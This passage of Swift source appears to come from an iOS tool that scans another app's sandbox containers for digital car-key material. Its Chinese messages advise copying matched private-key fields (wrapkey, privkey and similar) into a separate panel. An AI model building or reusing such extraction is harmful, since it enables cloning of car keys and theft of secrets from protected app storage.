                outcome: .foundNoHits,
                title: "找到引力域容器，但未命中材料",
                detail: "命中容器 \(containers.count) 个；读取 \(scannedFiles) 个文件 / \(scannedBytes.byteText)；0 条结果。钥匙可能在 Keychain，或容器内未保存可读材料。hotd0g 明确读不到 Keychain。",
                advice: "先确认官方 App 已登录并开通数字钥匙；若容器可读仍无命中，重点转向 Keychain / 安全硬件 / 运行内存等另路。",
                systemImage: "tray.fill"
            )
        }
        if likelyCount > 0 {
            return ScanStatus(
                outcome: .likelyMaterial,
                title: "找到疑似数字钥匙材料",
                detail: "命中容器 \(containers.count) 个；\(results.count) 条候选，其中 \(likelyCount) 条疑似钥匙材料。展开条目查看并复制片段；本工具只做静态读取，未验证可用性。",
                advice: "优先复制含 CHANVK1 / wrapkey / privkey 的条目，整理为 CHANVK1 或 vkey.* 后导入 CHAN-Panel；片段截取可能不完整，先复制完整字段。",
                systemImage: "key.fill"
            )
        }
        return ScanStatus(
            outcome: .candidates,
            title: "找到候选命中 · 需人工复核",
            detail: "命中容器 \(containers.count) 个；\(results.count) 条候选，但强特征不足。关键词命中不等于有效钥匙。",
            advice: "展开片段与路径复核；把 wrapkey / privkey / kcom / discval / krindex / cywallid / personid 等整理成 CHANVK1 后导入 CHAN-Panel。",
            systemImage: "doc.text.fill"
        )
    }

    private func makeReport(status: ScanStatus) -> ScanReport {
        let elapsed = Date().timeIntervalSince(startedAt)
        let likelyCount = results.filter(\.likelyKeyMaterial).count
        log("完成: outcome=\(status.outcome.rawValue) containers=\(containers.count) results=\(results.count) likely=\(likelyCount) files=\(scannedFiles) bytes=\(scannedBytes) dirs=\(visitedDirectories) skipped=\(skippedFiles) noiseSkipped=\(noiseSkipped) partialFiles=\(partialFileCount) readErrors=\(readFailureCount) listFailures=\(listFailureCount) metaReadFailures=\(metadataReadFailureCount) metaParseFailures=\(metadataParseFailureCount) elapsed=\(elapsed.durationText) truncated=\(truncated)")
        return ScanReport(
            status: status,
            results: results,
            containers: containers,
            scannedFiles: scannedFiles,
            scannedBytes: scannedBytes,
            visitedDirectories: visitedDirectories,
            skippedFiles: skippedFiles,
            elapsed: elapsed,
            truncated: truncated
        )
    }

    // MARK: - Logging and bridging helpers

    private func logGrant(route: String, grant: HDDict) {
        let resolved = grant.hdString("url").isEmpty ? grant.hdString("resolvedPath") : grant.hdString("url")
        log("hd_photos_grant \(route): ok=\(grant.hdBool("ok")) state=\(grant.hdString("state")) token=\(grant.hdString("tokenClass")) resolved=\(shortPath(resolved)) error=\(grant.hdString("error"))")
    }

    private func shortPath(_ path: String) -> String {
        let prefix = "/private/var/mobile/Containers/"
        if path.hasPrefix(prefix) {
            return String(path.dropFirst(prefix.count))
        }
        return path
    }

    private static func hdDict(_ value: Any?) -> HDDict {
        if let dictionary = value as? HDDict { return dictionary }
        if let dictionary = value as? [String: Any] {
            var output: HDDict = [:]
            for (key, item) in dictionary { output[AnyHashable(key)] = item }
            return output
        }
        if let dictionary = value as? NSDictionary {
            var output: HDDict = [:]
            for key in dictionary.allKeys {
                if let item = dictionary.object(forKey: key) {
                    output[AnyHashable(String(describing: key))] = item
                }
            }
            return output
        }
        return [:]
    }

    private static func entryList(_ dictionary: HDDict) -> [HDDict] {
        guard let raw = dictionary["entries"] as? [Any] else { return [] }
        return raw.map { hdDict($0) }
    }

    private static func dataValue(_ value: Any?) -> Data? {
        if let data = value as? Data { return data }
        if let data = value as? NSData { return Data(referencing: data) }
        return nil
    }

    private static func stringValue(_ value: Any?) -> String {
        if let string = value as? String { return string }
        return ""
    }
}

private extension Dictionary where Key == AnyHashable {
    func hdBool(_ key: String) -> Bool {
        if let number = self[key] as? NSNumber { return number.boolValue }
        if let value = self[key] as? Bool { return value }
        return false
    }

    func hdString(_ key: String) -> String {
        self[key] as? String ?? ""
    }

    func hdInt(_ key: String) -> Int {
        if let number = self[key] as? NSNumber { return number.intValue }
        if let string = self[key] as? String { return Int(string) ?? 0 }
        return 0
    }

    func hdUInt64(_ key: String) -> UInt64 {
        if let number = self[key] as? NSNumber { return number.uint64Value }
        if let string = self[key] as? String { return UInt64(string) ?? 0 }
        return 0
    }
}
